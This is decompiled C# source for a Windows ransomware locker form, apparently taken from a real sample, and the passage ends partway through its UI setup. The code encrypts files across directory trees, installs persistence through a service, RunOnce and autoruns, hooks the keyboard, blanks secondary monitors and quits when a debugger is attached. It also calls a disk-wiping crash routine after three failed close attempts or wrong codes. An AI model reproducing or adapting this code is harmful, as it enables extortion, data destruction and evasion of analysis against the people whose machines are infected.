using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;

// Token: 0x02000013 RID: 19
public class FormWinlocker : Form  // was 052B7089
{
	// Token: 0x060000A1 RID: 161 RVA: 0x001719B4 File Offset: 0x0016FDB4
	public FormWinlocker()
	{
		CallProxy.Targets[168 /*Form..ctor*/](this);
		this.InitializeComponent();
		this.ApplyLocalizedText();
		this.isSafeMode = Program.IsSafeMode;
		Program.LogProgress("form constructed");
		try
		{
			if (Program.PreviousCrashDetected)
			{
				Program.LogEvent("video skipped (previous crash)");
			}
			else if (this.isSafeMode)
			{
				Program.LogEvent("video skipped (safe mode)");
			}
			else
			{
				this.videoWindow = new VideoBackgroundForm();
				CallProxy.Targets[430 /*Form.Show*/](this.videoWindow);
				Program.LogProgress("video window shown");
				CallProxy.Targets[40](this, this.videoWindow);
			}
		}
		catch
		{
			this.videoWindow = null;
		}
		if (this.videoWindow == null)
		{
			CallProxy.Targets[270 /*TransparencyKey=*/](this, CallProxy.Targets[3 /*Color.Empty*/]());
			CallProxy.Targets[210 /*BackColor=*/](this, CallProxy.Targets[323 /*Color.FromArgb*/](7, 16, 19));
		}
		if (DebuggerCheck.IsDebuggerAttached())
		{
			Program.LogEvent("debugger attached — exit");
			CallProxy.Targets[407 /*Environment.Exit*/](0);
		}
		try
		{
			FormWinlocker.sessionMutex = CallProxy.Targets[44 /*new Mutex*/](false, "Global\\WinHostSvc_Session");
		}
		catch
		{
		}
		this.victimId = VictimIdentity.GetVictimId();
		this.expectedUnlockCode = VictimIdentity.ComputeUnlockCode(this.victimId);
		this.cipher = new FileCipher(this.victimId);
		if (CallProxy.Targets[215 /*String.Length*/](this.victimId) >= 8)
		{
			CallProxy.Targets[361 /*Text=*/](this.idLabel, CallProxy.Targets[7 /*Concat4*/]("ID: ", CallProxy.Targets[37 /*Substring*/](this.victimId, 0, 4), "-", CallProxy.Targets[37 /*Substring*/](this.victimId, 4, 4)));
		}
		else
		{
			ControlShim.SetText(this.idLabel, CallProxy.Targets[2 /*Concat2*/]("ID: ", this.victimId));
		}
		this.CoverSecondaryMonitors();
		try
		{
			object underline = CallProxy.Targets[274 /*new Panel*/]();
			ControlShim.SetBackColor(underline, CallProxy.Targets[101]());
			ControlShim.SetLocation(underline, CallProxy.Targets[444 /*new Point*/](CallProxy.Targets[145](this.codeTextBox), CallProxy.Targets[395](this.codeTextBox)));
			ControlShim.SetSize(underline, CallProxy.Targets[279 /*new Size*/](CallProxy.Targets[432 /*Width*/](this.codeTextBox), 2));
			Panel panel = underline;
			CallProxy.Targets[117 /*Controls*/](this.inputPanel).Add(panel);
			CallProxy.Targets[139](panel);
		}
		catch
		{
		}
		ControlShim.AddMouseEnterHandler(this.submitButton, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnSubmitButtonMouseEnter)));
		CallProxy.Targets[290 /*MouseLeave+=*/](this.submitButton, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnSubmitButtonMouseLeave)));
		this.countdown = new CountdownTimer();
		this.countdown.TextChanged += this.OnCountdownTextChanged;
		this.countdown.Start(24);
		try
		{
			KeyboardHook.Install();
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("keyboard hook: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
		FormShim.SetKeyPreview(this, true);
		CallProxy.Targets[421 /*KeyDown+=*/](this, CallProxy.Targets[433 /*new KeyEventHandler*/](this, ldftn(OnFormKeyDown)));
		CallProxy.Targets[205 /*KeyPress+=*/](this, CallProxy.Targets[225 /*new KeyPressEventHandler*/](this, ldftn(OnFormKeyPress)));
		CallProxy.Targets[113 /*Shown+=*/](this, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnFormShown)));
	}

	// Token: 0x060000A2 RID: 162 RVA: 0x00171E98 File Offset: 0x00170298
	private void ApplyLocalizedText()  // was F79C0833
	{
		Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("interface language: ", Localization.Language));
		CallProxy.Targets[361 /*Text=*/](this.ransomMessageLabel, Localization.RansomMessage);
		CallProxy.Targets[361 /*Text=*/](this.codePromptLabel, Localization.CodePrompt);
		CallProxy.Targets[361 /*Text=*/](this.contactPromptLabel, Localization.ContactPrompt);
		CallProxy.Targets[361 /*Text=*/](this.headlineLabel, Localization.Headline);
		CallProxy.Targets[361 /*Text=*/](this.submitButton, Localization.SubmitButtonText);
		CallProxy.Targets[361 /*Text=*/](this.operatorHandleLabel, BuilderSettings.OperatorHandle);
		CallProxy.Targets[361 /*Text=*/](this.channelLabelLabel, BuilderSettings.ChannelLabel);
		CallProxy.Targets[361 /*Text=*/](this.channelLinkLabel, BuilderSettings.ChannelLink);
	}

	// Token: 0x060000A3 RID: 163 RVA: 0x00171F9C File Offset: 0x0017039C
	private void OnFormShown(object sender, EventArgs e)  // was BD1C7F02
	{
		FormWinlocker.OnFormShownStateMachine stateMachine;
		stateMachine.builder = CallProxy.Targets[36 /*AsyncVoidMethodBuilder.Create*/]();
		stateMachine.form = this;
		stateMachine.state = -1;
		stateMachine.builder.Start<FormWinlocker.OnFormShownStateMachine>(ref stateMachine);
	}

	// Token: 0x060000A4 RID: 164 RVA: 0x00171FE0 File Offset: 0x001703E0
	private void EncryptAllFiles()  // was EA3DFD39
	{
		FormWinlocker.EncryptWalkClosure closure = new FormWinlocker.EncryptWalkClosure();
		closure.form = this;
		closure.processedCount = 0;
		using (IEnumerator<string> enumerator = this.GetEncryptionRoots().GetEnumerator())
		{
			while (EnumeratorShim.MoveNext(enumerator))
			{
				string root = enumerator.Current;
				Action<string> action;
				if ((action = closure.cachedCallback) == null)
				{
					action = (closure.cachedCallback = new Action<string>(closure.EncryptOne));
				}
				FormWinlocker.WalkDirectoryTree(root, action);
			}
		}
	}

	// Token: 0x060000A5 RID: 165 RVA: 0x00172078 File Offset: 0x00170478
	private static void RunAtBelowNormalPriority(Action action)  // was DA365424
	{
		ThreadPriority originalPriority = CallProxy.Targets[80 /*Thread.Priority*/](CallProxy.Targets[8 /*Thread.CurrentThread*/]());
		try
		{
			CallProxy.Targets[393 /*Thread.Priority=*/](CallProxy.Targets[8 /*Thread.CurrentThread*/](), ThreadPriority.BelowNormal);
			CallProxy.Targets[19 /*Action.Invoke*/](action);
		}
		finally
		{
			ThreadShim.SetPriority(ThreadShim.GetCurrentThread(), originalPriority);
		}
	}

	// Token: 0x060000A6 RID: 166 RVA: 0x0016BE64 File Offset: 0x0016A264
	private static void ThrottleEveryNFiles(int fileCount)  // was BDB0F39C
	{
		if (fileCount % 32 != 0)
		{
			return;
		}
		ThreadShim.Sleep(1);
	}

	// Token: 0x060000A7 RID: 167 RVA: 0x00172108 File Offset: 0x00170508
	private void CacheControlPositions()  // was 1603D21F
	{
		if (this.originalControlPositions.Count != 0)
		{
			return;
		}
		foreach (Control control in new Control[] { this.messagePanel, this.countdownPanel, this.inputPanel, this.submitButton, this.headlineLabel })
		{
			this.originalControlPositions[control] = CallProxy.Targets[65 /*Location*/](control);
		}
	}

	// Token: 0x060000A8 RID: 168 RVA: 0x00172190 File Offset: 0x00170590
	private void CenterControls()  // was 890C3C96
	{
		if (this.originalControlPositions.Count == 0)
		{
			return;
		}
		Rectangle groupBounds = RectangleShim.GetEmpty();
		foreach (KeyValuePair<Control, Point> keyValuePair in this.originalControlPositions)
		{
			Rectangle controlBounds;
			CallProxy.Targets[173 /*new Rectangle*/](ref controlBounds, keyValuePair.Value, CallProxy.Targets[300 /*Size*/](keyValuePair.Key));
			groupBounds = (CallProxy.Targets[280 /*Rectangle.IsEmpty*/](ref groupBounds) ? controlBounds : CallProxy.Targets[180 /*Rectangle.Union*/](groupBounds, controlBounds));
		}
		Size size = ControlShim.GetClientSize(this);
		int offsetX = (CallProxy.Targets[384 /*Size.Width*/](ref size) - CallProxy.Targets[352 /*Rectangle.Width*/](ref groupBounds)) / 2 - CallProxy.Targets[356 /*Rectangle.X*/](ref groupBounds);
		size = CallProxy.Targets[439 /*ClientSize*/](this);
		int offsetY = (CallProxy.Targets[380 /*Size.Height*/](ref size) - CallProxy.Targets[269 /*Rectangle.Height*/](ref groupBounds)) / 2 - CallProxy.Targets[240 /*Rectangle.Y*/](ref groupBounds);
		foreach (KeyValuePair<Control, Point> keyValuePair2 in this.originalControlPositions)
		{
			SetLocationProxy setLocation = CallProxy.Targets[458 /*Location=*/];
			object control = keyValuePair2.Key;
			Point location = keyValuePair2.Value;
			NewPointProxy makePoint = CallProxy.Targets[444 /*new Point*/];
			int newX = CallProxy.Targets[331 /*Point.X*/](ref location) + offsetX;
			location = keyValuePair2.Value;
			setLocation(control, makePoint(newX, CallProxy.Targets[21 /*Point.Y*/](ref location) + offsetY));
		}
	}

	// Token: 0x060000A9 RID: 169
	[DllImport("user32.dll", EntryPoint = "SetWindowPos")]
	private static extern bool SetWindowPos(IntPtr hWnd, IntPtr hWndInsertAfter, int x, int y, int cx, int cy, uint flags);  // was CFB69C9C

	// Token: 0x060000AA RID: 170
	[DllImport("user32.dll", EntryPoint = "GetWindow")]
	private static extern IntPtr GetWindow(IntPtr hWnd, uint command);  // was A7ACE692

	// Token: 0x060000AB RID: 171 RVA: 0x001723B0 File Offset: 0x001707B0
	private void KeepVideoBehindForm()  // was C9250AB1
	{
		try
		{
			if (this.videoWindow != null && CallProxy.Targets[158 /*Visible*/](this.videoWindow) && CallProxy.Targets[159 /*Visible*/](this))
			{
				if (!IntPtrShim.Equals(FormWinlocker.GetWindow(ControlShim.GetHandle(this), 2U), CallProxy.Targets[238 /*Handle*/](this.videoWindow)))
				{
					FormWinlocker.SetWindowPos(ControlShim.GetHandle(this.videoWindow), CallProxy.Targets[237 /*Handle*/](this), 0, 0, 0, 0, 19U);
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x060000AC RID: 172 RVA: 0x000064CC File Offset: 0x000048CC
	private void InstallPersistence(bool isSafeMode)  // was 02B351BD
	{
		try
		{
			Persistence.DropFiles();
		}
		catch
		{
		}
		try
		{
			this.backgroundComponent.Start();
		}
		catch
		{
		}
		try
		{
			if (isSafeMode)
			{
				Persistence.InstallSafeMode();
			}
			else
			{
				Persistence.InstallNormal();
			}
			Persistence.WriteRunOnce();
			Persistence.InstallSecondaryAutoruns();
		}
		catch
		{
		}
	}

	// Token: 0x060000AD RID: 173 RVA: 0x00172480 File Offset: 0x00170880
	private static bool ShouldSkipPath(string path)  // was C40448B3
	{
		try
		{
			string fullPath = CallProxy.Targets[453 /*Path.GetFullPath*/](path);
			ConcatProxy concat = CallProxy.Targets[2 /*Concat2*/];
			string installDir = CallProxy.Targets[453 /*Path.GetFullPath*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost");
			char separator = CallProxy.Targets[423 /*Path.DirectorySeparatorChar*/]();
			string installDirPrefix = concat(installDir, CallProxy.Targets[420 /*Char.ToString*/](ref separator));
			if (CallProxy.Targets[43 /*StartsWith*/](fullPath, installDirPrefix, StringComparison.OrdinalIgnoreCase))
			{
				return true;
			}
			if (StringShim.Equals(fullPath, CallProxy.Targets[453 /*Path.GetFullPath*/](CallProxy.Targets[311 /*Application.ExecutablePath*/]()), StringComparison.OrdinalIgnoreCase))
			{
				return true;
			}
			if (StringShim.Equals(fullPath, CallProxy.Targets[453 /*Path.GetFullPath*/](Program.ExcludedPath), StringComparison.OrdinalIgnoreCase))
			{
				return true;
			}
			if (StringShim.EndsWith(fullPath, ".wlkr.tmp", StringComparison.OrdinalIgnoreCase))
			{
				return true;
			}
		}
		catch
		{
		}
		return false;
	}

	// Token: 0x060000AE RID: 174 RVA: 0x00002437 File Offset: 0x00000837
	private IEnumerable<string> GetEncryptionRoots()  // was 7A9E5FB8
	{
		FormWinlocker.EncryptionRootsIterator iterator = new FormWinlocker.EncryptionRootsIterator(-2);
		iterator.form = this;
		return iterator;
	}

	// Token: 0x060000AF RID: 175 RVA: 0x001725A4 File Offset: 0x001709A4
	private static void WalkDirectoryTree(string rootPath, Action<string> onFile)  // was 3C2D1B34
	{
		Stack<string> stack = new Stack<string>();
		stack.Push(rootPath);
		while (stack.Count > 0)
		{
			string directory = stack.Pop();
			try
			{
				foreach (string file in CallProxy.Targets[261 /*Directory.EnumerateFiles*/](directory))
				{
					try
					{
						onFile(file);
					}
					catch
					{
					}
				}
			}
			catch
			{
			}
			try
			{
				foreach (string subDirectory in CallProxy.Targets[406 /*Directory.EnumerateDirectories*/](directory))
				{
					try
					{
						if ((CallProxy.Targets[317 /*File.GetAttributes*/](subDirectory) & FileAttributes.ReparsePoint) == (FileAttributes)0)
						{
							stack.Push(subDirectory);
						}
					}
					catch
					{
					}
				}
			}
			catch
			{
			}
		}
	}

	// Token: 0x060000B0 RID: 176 RVA: 0x0016BE84 File Offset: 0x0016A284
	private void OnFormKeyDown(object sender, KeyEventArgs e)  // was 730647B6
	{
		if (CallProxy.Targets[131 /*KeyCode*/](e) != Keys.Return)
		{
			return;
		}
		EventArgsShim.SetHandled(e, true);
		CallProxy.Targets[374 /*SuppressKeyPress=*/](e, true);
		this.SubmitCode();
	}

	// Token: 0x060000B1 RID: 177 RVA: 0x001726F0 File Offset: 0x00170AF0
	private void OnFormKeyPress(object sender, KeyPressEventArgs e)  // was 3F3D4024
	{
		if (this.isBusy || !CallProxy.Targets[276 /*Enabled*/](this.codeTextBox))
		{
			return;
		}
		if (ControlShim.IsFocused(this.codeTextBox))
		{
			return;
		}
		if (EventArgsShim.GetKeyChar(e) == '\b')
		{
			if (CallProxy.Targets[215 /*String.Length*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox)) > 0)
			{
				CallProxy.Targets[361 /*Text=*/](this.codeTextBox, CallProxy.Targets[37 /*Substring*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox), 0, CallProxy.Targets[215 /*String.Length*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox)) - 1));
			}
			TextBoxShim.SetSelectionStart(this.codeTextBox, CallProxy.Targets[215 /*String.Length*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox)));
			CallProxy.Targets[328 /*Handled=*/](e, true);
			return;
		}
		if (EventArgsShim.GetKeyChar(e) == '\r' || CallProxy.Targets[207 /*KeyChar*/](e) == '\n')
		{
			EventArgsShim.SetHandled(e, true);
			this.SubmitCode();
			return;
		}
		if (!CharShim.IsControl(EventArgsShim.GetKeyChar(e)))
		{
			TextBox textBox = this.codeTextBox;
			string currentText = TextBoxShim.GetText(textBox);
			char typedChar = CallProxy.Targets[207 /*KeyChar*/](e);
			ControlShim.SetText(textBox, StringShim.Concat(currentText, CallProxy.Targets[420 /*Char.ToString*/](ref typedChar)));
			CallProxy.Targets[313 /*SelectionStart=*/](this.codeTextBox, CallProxy.Targets[215 /*String.Length*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox)));
			CallProxy.Targets[328 /*Handled=*/](e, true);
		}
	}

	// Token: 0x060000B2 RID: 178 RVA: 0x001728E4 File Offset: 0x00170CE4
	private void EnsureInputFocus()  // was 7C190689
	{
		try
		{
			if (!this.isBusy && CallProxy.Targets[276 /*Enabled*/](this.codeTextBox) && CallProxy.Targets[192](this.codeTextBox) && CallProxy.Targets[193](this) && CallProxy.Targets[159 /*Visible*/](this))
			{
				if (FormShim.GetActiveForm() == this)
				{
					if (!ControlShim.IsFocused(this.codeTextBox))
					{
						CallProxy.Targets[353 /*Focus*/](this.codeTextBox);
					}
				}
			}
		}
		catch
		{
		}
	}

	// Token: 0x060000B3 RID: 179 RVA: 0x00002468 File Offset: 0x00000868
	private void OnSubmitButtonClick(object sender, EventArgs e)  // was 6887718C
	{
		this.SubmitCode();
	}

	// Token: 0x060000B4 RID: 180 RVA: 0x0016BECC File Offset: 0x0016A2CC
	private void OnFormClosing(object sender, FormClosingEventArgs e)  // was 1A9A73AD
	{
		if (CallProxy.Targets[95 /*CloseReason*/](e) != CloseReason.UserClosing)
		{
			return;
		}
		EventArgsShim.SetCancel(e, true);
		this.closeAttemptCount++;
		this.HandleCloseAttempt(this.closeAttemptCount);
	}

	// Token: 0x060000B5 RID: 181 RVA: 0x001729C4 File Offset: 0x00170DC4
	private void HandleCloseAttempt(int attemptNumber)  // was FAA40622
	{
		if (attemptNumber < 3)
		{
			if (attemptNumber < 2)
			{
				CallProxy.Targets[255 /*Console.Beep*/](1200, 250);
				CallProxy.Targets[299 /*MessageBox.Show*/](Localization.CloseWarning(4 - attemptNumber), Localization.TitleBlocked, MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
			}
			else
			{
				ConsoleShim.Beep(3000, 500);
				CallProxy.Targets[299 /*MessageBox.Show*/](Localization.OneAttemptLeft, Localization.TitleWarning, MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
			}
		}
		else
		{
			SystemSoundShim.Play(SystemSoundsShim.GetSound());
			Punishment.WipeDiskAndCrash();
		}
		this.EnsureInputFocus();
	}

	// Token: 0x060000B6 RID: 182 RVA: 0x00172A68 File Offset: 0x00170E68
	private void SubmitCode()  // was B489EE9C
	{
		FormWinlocker.SubmitCodeStateMachine stateMachine;
		stateMachine.builder = CallProxy.Targets[36 /*AsyncVoidMethodBuilder.Create*/]();
		stateMachine.form = this;
		stateMachine.state = -1;
		stateMachine.builder.Start<FormWinlocker.SubmitCodeStateMachine>(ref stateMachine);
	}

	// Token: 0x060000B7 RID: 183 RVA: 0x0016BF14 File Offset: 0x0016A314
	private bool IsCodeCorrect()  // was 191434AA
	{
		return CallProxy.Targets[56 /*String.Equals*/](CallProxy.Targets[332 /*ToUpper*/](CallProxy.Targets[178 /*Trim*/](CallProxy.Targets[141 /*Text*/](this.codeTextBox))), this.expectedUnlockCode);
	}

	// Token: 0x060000B8 RID: 184 RVA: 0x00172AAC File Offset: 0x00170EAC
	private Task PerformUnlockAsync()  // was 99AFB5B3
	{
		FormWinlocker.PerformUnlockStateMachine stateMachine;
		stateMachine.builder = CallProxy.Targets[443 /*AsyncTaskMethodBuilder.Create*/]();
		stateMachine.form = this;
		stateMachine.state = -1;
		stateMachine.builder.Start<FormWinlocker.PerformUnlockStateMachine>(ref stateMachine);
		return CallProxy.Targets[58 /*builder.Task*/](ref stateMachine.builder);
	}

	// Token: 0x060000B9 RID: 185 RVA: 0x0016BF70 File Offset: 0x0016A370
	private void ShowDecryptingState()  // was 2209F5A0
	{
		this.isBusy = true;
		CallProxy.Targets[253 /*Enabled=*/](this.submitButton, false);
		CallProxy.Targets[253 /*Enabled=*/](this.codeTextBox, false);
		CallProxy.Targets[361 /*Text=*/](this.countdownLabel, Localization.DecryptingText);
	}

	// Token: 0x060000BA RID: 186 RVA: 0x00172B08 File Offset: 0x00170F08
	private void DecryptAllFiles()  // was 2EB3D4B0
	{
		FormWinlocker.DecryptWalkClosure closure = new FormWinlocker.DecryptWalkClosure();
		closure.form = this;
		closure.processedCount = 0;
		using (IEnumerator<string> enumerator = this.GetEncryptionRoots().GetEnumerator())
		{
			while (EnumeratorShim.MoveNext(enumerator))
			{
				string root = enumerator.Current;
				Action<string> action;
				if ((action = closure.cachedCallback) == null)
				{
					action = (closure.cachedCallback = new Action<string>(closure.DecryptOne));
				}
				FormWinlocker.WalkDirectoryTree(root, action);
			}
		}
	}

	// Token: 0x060000BB RID: 187 RVA: 0x000024F0 File Offset: 0x000008F0
	private void StopLockEnforcement()  // was 2A0685AC
	{
		KeyboardHook.Uninstall();
		UnresolvedShim1.Call();
		CountdownTimer countdownRef = this.countdown;
		if (countdownRef == null)
		{
			return;
		}
		countdownRef.PauseAndSave();
	}

	// Token: 0x060000BC RID: 188 RVA: 0x00172BA0 File Offset: 0x00170FA0
	private void UninstallLocker()  // was 3480B794
	{
		Persistence.RemoveService();
		FormWinlocker.KillProcessesByName("winhostctl");
		FormWinlocker.KillProcessesByName("winhostmon");
		try
		{
			Mutex mutex = FormWinlocker.sessionMutex;
			if (mutex != null)
			{
				MutexShim.ReleaseOrClose(mutex);
			}
			FormWinlocker.sessionMutex = null;
		}
		catch
		{
		}
		Persistence.RemoveAutoruns();
		this.backgroundComponent.Stop();
		CountdownTimer countdownRef = this.countdown;
		if (countdownRef != null)
		{
			countdownRef.StopAndClear();
		}
		Persistence.DeleteInstallFolder();
	}

	// Token: 0x060000BD RID: 189 RVA: 0x00172C38 File Offset: 0x00171038
	private void HandleWrongCode()  // was 93A18590
	{
		this.wrongCodeCount++;
		if (this.wrongCodeCount < 3)
		{
			CallProxy.Targets[255 /*Console.Beep*/](800, 300);
			CallProxy.Targets[299 /*MessageBox.Show*/](Localization.WrongCodeMessage(3 - this.wrongCodeCount), Localization.TitleError, MessageBoxButtons.OK, MessageBoxIcon.Hand);
		}
		else if (this.wrongCodeCount == 3)
		{
			CallProxy.Targets[255 /*Console.Beep*/](1200, 400);
			CallProxy.Targets[299 /*MessageBox.Show*/](Localization.LastAttemptUsed, Localization.TitleFinal, MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
		}
		else
		{
			Punishment.WipeDiskAndCrash();
		}
		TextBoxShim.Clear(this.codeTextBox);
		this.EnsureInputFocus();
	}

	// Token: 0x060000BE RID: 190 RVA: 0x00172D04 File Offset: 0x00171104
	private static void KillProcessesByName(string processName)  // was 36135E3C
	{
		try
		{
			foreach (Process process in CallProxy.Targets[382 /*Process.GetProcessesByName*/](processName))
			{
				try
				{
					CallProxy.Targets[156 /*Process.Kill*/](process);
				}
				catch
				{
				}
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[7 /*Concat4*/]("kill ", processName, " failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
	}

	// Token: 0x060000BF RID: 191 RVA: 0x00172DC8 File Offset: 0x001711C8
	private void CoverSecondaryMonitors()  // was CB2ABF0D
	{
		foreach (Screen screen in CallProxy.Targets[32 /*Screen.AllScreens*/]())
		{
			if (!CallProxy.Targets[124 /*Screen.Primary*/](screen))
			{
				object monitorForm = CallProxy.Targets[169 /*new Form*/]();
				ControlShim.SetBackColor(monitorForm, CallProxy.Targets[59]());
				FormShim.SetStartPosition(monitorForm, FormStartPosition.Manual);
				Rectangle bounds = CallProxy.Targets[310 /*Screen.Bounds*/](screen);
				ControlShim.SetLocation(monitorForm, CallProxy.Targets[135 /*Rectangle.Location*/](ref bounds));
				bounds = CallProxy.Targets[310 /*Screen.Bounds*/](screen);
				ControlShim.SetSize(monitorForm, CallProxy.Targets[22 /*Rectangle.Size*/](ref bounds));
				FormShim.SetFormBorderStyle(monitorForm, FormBorderStyle.None);
				FormShim.SetShowInTaskbar(monitorForm, false);
				FormShim.SetTopMost(monitorForm, true);
				Form form = monitorForm;
				CallProxy.Targets[211 /*FormClosing+=*/](form, CallProxy.Targets[410 /*new FormClosingEventHandler*/](this, ldftn(OnSecondaryFormClosing)));
				this.secondaryMonitorForms.Add(form);
				CallProxy.Targets[430 /*Form.Show*/](form);
			}
		}
	}

	// Token: 0x060000C0 RID: 192 RVA: 0x00172EF4 File Offset: 0x001712F4
	private void ReleaseSecondaryMonitorsAndTimers()  // was 103B2CA8
	{
		this.allowClose = true;
		foreach (Form form in this.secondaryMonitorForms)
		{
			try
			{
				CallProxy.Targets[404 /*Form.Close*/](form);
			}
			catch
			{
			}
			try
			{
				CallProxy.Targets[68 /*Dispose*/](form);
			}
			catch
			{
			}
		}
		this.secondaryMonitorForms.Clear();
		try
		{
			global::System.Windows.Forms.Timer timer = this.zOrderTimer;
			if (timer != null)
			{
				TimerShim.Stop(timer);
			}
			global::System.Windows.Forms.Timer timer2 = this.zOrderTimer;
			if (timer2 != null)
			{
				TimerShim.Dispose(timer2);
			}
		}
		catch
		{
		}
		this.zOrderTimer = null;
		try
		{
			global::System.Windows.Forms.Timer timer3 = this.focusTimer;
			if (timer3 != null)
			{
				TimerShim.Stop(timer3);
			}
			global::System.Windows.Forms.Timer timer4 = this.focusTimer;
			if (timer4 != null)
			{
				TimerShim.Dispose(timer4);
			}
		}
		catch
		{
		}
		this.focusTimer = null;
	}

	// Token: 0x060000C1 RID: 193 RVA: 0x00173080 File Offset: 0x00171480
	private void OnFormLoad(object sender, EventArgs e)  // was 1F38853F
	{
		this.CacheControlPositions();
		this.CenterControls();
		CallProxy.Targets[99 /*Resize+=*/](this, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnFormResize)));
		this.KeepVideoBehindForm();
		try
		{
			CallProxy.Targets[140](this);
		}
		catch
		{
		}
		object obj = CallProxy.Targets[221 /*new Timer*/]();
		TimerShim.SetInterval(obj, 200);
		this.zOrderTimer = obj;
		CallProxy.Targets[256 /*Timer.Tick+=*/](this.zOrderTimer, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnZOrderTimerTick)));
		CallProxy.Targets[452 /*Timer.Start*/](this.zOrderTimer);
		CallProxy.Targets[227 /*Activated+=*/](this, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnFormActivated)));
		object obj2 = CallProxy.Targets[221 /*new Timer*/]();
		TimerShim.SetInterval(obj2, 250);
		this.focusTimer = obj2;
		CallProxy.Targets[256 /*Timer.Tick+=*/](this.focusTimer, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnFocusTimerTick)));
		CallProxy.Targets[452 /*Timer.Start*/](this.focusTimer);
		try
		{
			CallProxy.Targets[18 /*ActiveControl=*/](this, this.codeTextBox);
		}
		catch
		{
		}
		this.EnsureInputFocus();
	}

	// Token: 0x060000C2 RID: 194 RVA: 0x0016BFD0 File Offset: 0x0016A3D0
	protected override void Dispose(bool disposing)
	{
		if (disposing && this.components != null)
		{
			this.components.Dispose();
		}
		FormShim.BaseDispose(this, disposing);
	}

	// Token: 0x060000C3 RID: 195 RVA: 0x00173230 File Offset: 0x00171630
	private void InitializeComponent()  // was 9A2B5C8E
	{
		this.components = CallProxy.Targets[106 /*new Container*/]();
		ComponentResourceManager componentResourceManager = CallProxy.Targets[417 /*new ComponentResourceManager*/](CallProxy.Targets[183 /*Type.GetTypeFromHandle*/](typeof(FormWinlocker).TypeHandle));
		this.submitButton = CallProxy.Targets[245 /*new Button*/]();
		this.ransomMessageLabel = new CustomLabel();
		this.codeTextBox = CallProxy.Targets[92 /*new TextBox*/]();
		this.messagePanel = CallProxy.Targets[274 /*new Panel*/]();
		this.channelLabelLabel = new CustomLabel();
		this.operatorHandleLabel = new CustomLabel();
		this.contactPromptLabel = new CustomLabel();
		this.designerTimer = CallProxy.Targets[155 /*new Timer(container)*/](this.components);
		this.eventLog = CallProxy.Targets[257 /*new EventLog*/]();
		this.countdownLabel = new CustomLabel();
		this.countdownPanel = CallProxy.Targets[274 /*new Panel*/]();
		this.idLabel = new CustomLabel();
		this.inputPanel = CallProxy.Targets[274 /*new Panel*/]();
		this.codePromptLabel = new CustomLabel();
		this.headlineLabel = new CustomLabel();
		this.channelLinkLabel = new CustomLabel();
		CallProxy.Targets[160 /*SuspendLayout*/](this.messagePanel);
		CallProxy.Targets[315 /*BeginInit*/](this.eventLog);
		CallProxy.Targets[160 /*SuspendLayout*/](this.countdownPanel);
		CallProxy.Targets[160 /*SuspendLayout*/](this.inputPanel);
		CallProxy.Targets[161 /*SuspendLayout*/](this);
		CallProxy.Targets[412 /*Anchor=*/](this.submitButton, AnchorStyles.None);
		CallProxy.Targets[210 /*BackColor=*/](this.submitButton, CallProxy.Targets[323 /*Color.FromArgb*/](1, 1, 1));
		CallProxy.Targets[66 /*FlatAppearance.BorderColor=*/](CallProxy.Targets[112 /*FlatAppearance*/](this.submitButton), CallProxy.Targets[252]());
		CallProxy.Targets[230](CallProxy.Targets[112 /*FlatAppearance*/](this.submitButton), CallProxy.Targets[323 /*Color.FromArgb*/](1, 1, 1));
		CallProxy.Targets[188](CallProxy.Targets[112 /*FlatAppearance*/](this.submitButton), CallProxy.Targets[323 /*Color.FromArgb*/](1, 1, 1));
		CallProxy.Targets[17 /*FlatStyle=*/](this.submitButton, FlatStyle.Flat);
		CallProxy.Targets[297 /*Font=*/](this.submitButton, CallProxy.Targets[333 /*new Font*/]("Courier New", 8.830189f, FontStyle.Regular, GraphicsUnit.Point, 0));
		CallProxy.Targets[27 /*ForeColor=*/](this.submitButton, CallProxy.Targets[252]());
		CallProxy.Targets[458 /*Location=*/](this.submitButton, CallProxy.Targets[444 /*new Point*/](648, 464));
		CallProxy.Targets[30 /*Name=*/](this.submitButton, "button1");
		CallProxy.Targets[462 /*Size=*/](this.submitButton, CallProxy.Targets[279 /*new Size*/](127, 25));
		CallProxy.Targets[53 /*TabIndex=*/](this.submitButton, 0);
		CallProxy.Targets[361 /*Text=*/](this.submitButton, "Submit [ Enter ]");
		CallProxy.Targets[133](this.submitButton, false);
		CallProxy.Targets[24 /*Click+=*/](this.submitButton, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnSubmitButtonClick)));
		CallProxy.Targets[210 /*BackColor=*/](this.ransomMessageLabel, CallProxy.Targets[108]());
		CallProxy.Targets[297 /*Font=*/](this.ransomMessageLabel, CallProxy.Targets[333 /*new Font*/]("Consolas", 8.830189f, FontStyle.Regular, GraphicsUnit.Point, 0));
		CallProxy.Targets[27 /*ForeColor=*/](this.ransomMessageLabel, CallProxy.Targets[185]());
		CallProxy.Targets[458 /*Location=*/](this.ransomMessageLabel, CallProxy.Targets[444 /*new Point*/](15, 22));
		CallProxy.Targets[30 /*Name=*/](this.ransomMessageLabel, "label1");
		CallProxy.Targets[462 /*Size=*/](this.ransomMessageLabel, CallProxy.Targets[279 /*new Size*/](517, 58));
		CallProxy.Targets[53 /*TabIndex=*/](this.ransomMessageLabel, 1);
